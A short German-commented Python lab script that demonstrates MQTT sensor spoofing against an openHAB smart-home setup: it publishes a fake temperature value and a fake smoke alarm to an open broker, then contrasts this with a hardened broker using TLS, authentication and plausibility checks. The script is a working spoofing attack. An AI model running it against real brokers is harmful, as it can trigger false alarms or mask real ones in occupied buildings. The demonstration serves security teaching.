"""Szenario B: Sensor-Spoofing ueber einen offenen MQTT-Broker.

Veroeffentlicht einen gefaelschten Messwert und einen gefaelschten Rauchalarm auf
dem eigenen Labor-Broker, um zu zeigen, dass openHAB echte nicht von gefaelschten
Daten unterscheiden kann, solange der Kanal ungeschuetzt ist. Nur im eigenen Labor.
"""
import time

import paho.mqtt.client as mqtt

from _lab import banner, bestaetige, cfg

TOPIC_TEMP = "smarthome/serverraum/temperatur"
TOPIC_RAUCH = "smarthome/kueche/rauch"


def main():
    banner("Szenario B - gefaelschten Messwert einspeisen")
    host = cfg("MQTT_HOST", "10.42.0.10")
    port = int(cfg("MQTT_PORT", "1883"))
    bestaetige(f"mqtt://{host}:{port}")

    client = mqtt.Client()
    client.connect(host, port, keepalive=10)
    client.loop_start()

    print(f"\n[1] Falsche Temperatur auf {TOPIC_TEMP}: 3 Grad")
    client.publish(TOPIC_TEMP, "3", qos=0)
    time.sleep(2)

    print(f"[2] Falscher Rauchalarm auf {TOPIC_RAUCH}: ON")
    client.publish(TOPIC_RAUCH, "ON", qos=0)
    time.sleep(1)

    client.loop_stop()
    client.disconnect()
    print("\nErwartung (verwundbar): die Regel 'Rauchalarm' loest den Alarm aus.")
    print("Gegenprobe (gehaertet): Broker verlangt TLS+Auth, Veroeffentlichen")
    print("wird abgewiesen; zusaetzlich verwirft die Regel unplausible Werte.")


if __name__ == "__main__":
    main()
